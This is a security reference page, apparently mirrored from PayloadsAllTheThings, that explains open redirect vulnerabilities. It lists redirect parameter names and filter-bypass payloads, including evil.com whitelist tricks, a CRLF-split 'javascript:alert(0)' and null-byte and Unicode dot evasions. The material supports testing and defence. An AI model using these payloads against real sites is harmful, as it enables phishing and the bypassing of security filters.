# Open Redirect

Source page: https://hexbrainai.com/payloads/Open%20Redirect

## Overview

> Un-validated redirects and forwards are possible when a web application accepts untrusted input that could cause the web application to redirect the request to a URL contained within untrusted input. By modifying untrusted URL input to a malicious site, an attacker may successfully launch a phishing scam and steal user credentials. Because the server name in the modified link is identical to the original site, phishing attempts may have a more trustworthy appearance. Un-validated redirect and forward attacks can also be used to maliciously craft a URL that would pass the application’s access control check and then forward the attacker to privileged functions that they would normally not be able to access.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Open%20Redirect/README.md#open-url-redirect

## Methodology

An open redirect vulnerability occurs when a web application or server uses unvalidated, user-supplied input to redirect users to other sites. This can allow an attacker to craft a link to the vulnerable site which redirects to a malicious site of their choosing.

Attackers can leverage this vulnerability in phishing campaigns, session theft, or forcing a user to perform an action without their consent.

Example
: A web application has a feature that allows users to click on a link and be automatically redirected to a saved preferred homepage. This might be implemented like so:

ps1
Copy

```
https://example.com/redirect?url=https://userpreferredsite.com
```

An attacker could exploit an open redirect here by replacing the
userpreferredsite.com
with a link to a malicious website. They could then distribute this link in a phishing email or on another website. When users click the link, they're taken to the malicious website.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Open%20Redirect/README.md#methodology

## HTTP Redirection Status Code

HTTP Redirection status codes, those starting with 3, indicate that the client must take additional action to complete the request. Here are some of the most common ones:

- 300 Multiple Choices - This indicates that the request has more than one possible response. The client should choose one of them.
- 301 Moved Permanently - This means that the resource requested has been permanently moved to the URL given by the Location headers. All future requests should use the new URI.
- 302 Found - This response code means that the resource requested has been temporarily moved to the URL given by the Location headers. Unlike 301, it does not mean that the resource has been permanently moved, just that it is temporarily located somewhere else.
- 303 See Other - The server sends this response to direct the client to get the requested resource at another URI with a GET request.
- 304 Not Modified - This is used for caching purposes. It tells the client that the response has not been modified, so the client can continue to use the same cached version of the response.
- 305 Use Proxy - The requested resource must be accessed through a proxy provided in the Location header.
- 307 Temporary Redirect - This means that the resource requested has been temporarily moved to the URL given by the Location headers, and future requests should still use the original URI.
- 308 Permanent Redirect - This means the resource has been permanently moved to the URL given by the Location headers, and future requests should use the new URI. It is similar to 301 but does not allow the HTTP method to change.

Sources:
- https://httpstatuses.com/300
- https://httpstatuses.com/301
- https://httpstatuses.com/302
- https://httpstatuses.com/303
- https://httpstatuses.com/304
- https://httpstatuses.com/305
- https://httpstatuses.com/307
- https://httpstatuses.com/308
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Open%20Redirect/README.md#http-redirection-status-code

## Redirect Methods > Path-based Redirects

Instead of query parameters, redirection logic may rely on the path:

- Using slashes in URLs: https://example.com/redirect/http://malicious.com
- Injecting relative paths: https://example.com/redirect/../http://malicious.com

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Open%20Redirect/README.md#path-based-redirects

## Redirect Methods > JavaScript-based Redirects

If the application uses JavaScript for redirects, attackers may manipulate script variables:

Example
:

javascript
2 lines
Copy

```
var redirectTo = "http://trusted.com";
window.location = redirectTo;
```

Payload
:
?redirectTo=http://malicious.com

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Open%20Redirect/README.md#javascript-based-redirects

## Redirect Methods > Common Query Parameters

powershell
21 lines
Copy

```
?checkout_url={payload}
?continue={payload}
?dest={payload}
?destination={payload}
?go={payload}
?image_url={payload}
?next={payload}
?redir={payload}
?redirect_uri={payload}
?redirect_url={payload}
?redirect={payload}
?return_path={payload}
?return_to={payload}
?return={payload}
?returnTo={payload}
?rurl={payload}
?target={payload}
?url={payload}
?view={payload}
/{payload}
/redirect/{payload}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Open%20Redirect/README.md#common-query-parameters

## Filter Bypass

- Using a whitelisted domain or keyword powershell Copy www.whitelisted.com.evil.com redirect to evil.com
- Using CRLF to bypass "javascript" blacklisted keyword powershell Copy java%0d%0ascript%0d%0a:alert(0)
- Using " // " and " //// " to bypass "http" blacklisted keyword powershell 2 lines Copy 1 2 //google.com ////google.com
- Using "https:" to bypass " // " blacklisted keyword powershell Copy https:google.com
- Using " \/\/ " to bypass " // " blacklisted keyword powershell 2 lines Copy 1 2 \/\/google.com/ /\/google.com/
- Using " %E3%80%82 " to bypass "." blacklisted character powershell 2 lines Copy 1 2 /?redir=google。com //google%E3%80%82com
- Using null byte " %00 " to bypass blacklist filter powershell Copy //google%00.com
- Using HTTP Parameter Pollution powershell Copy ?next=whitelisted.com&next=google.com
- Using "@" character. Common Internet Scheme Syntax powershell 2 lines Copy 1 2 //<user>:<password>@<host>:<port>/<url-path> http:// [email protected] /
- Creating folder as their domain powershell 2 lines Copy 1 2 http://www.yoursite.com/http://www.theirsite.com/ http://www.yoursite.com/folder/www.folder.com
- Using " ? " character, browser will translate it to " /? " powershell 2 lines Copy 1 2 http://www.yoursite.com?http://www.theirsite.com/ http://www.yoursite.com?folder/www.folder.com
- Host/Split Unicode Normalization powershell 2 lines Copy 1 2 https://evil.c℀.example.com . ---> https://evil.ca/c.example.com http://a.com／X.b.com

Sources:
- https://datatracker.ietf.org/doc/html/rfc1738
- https://hexbrainai.com/cdn-cgi/l/email-protection
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Open%20Redirect/README.md#filter-bypass
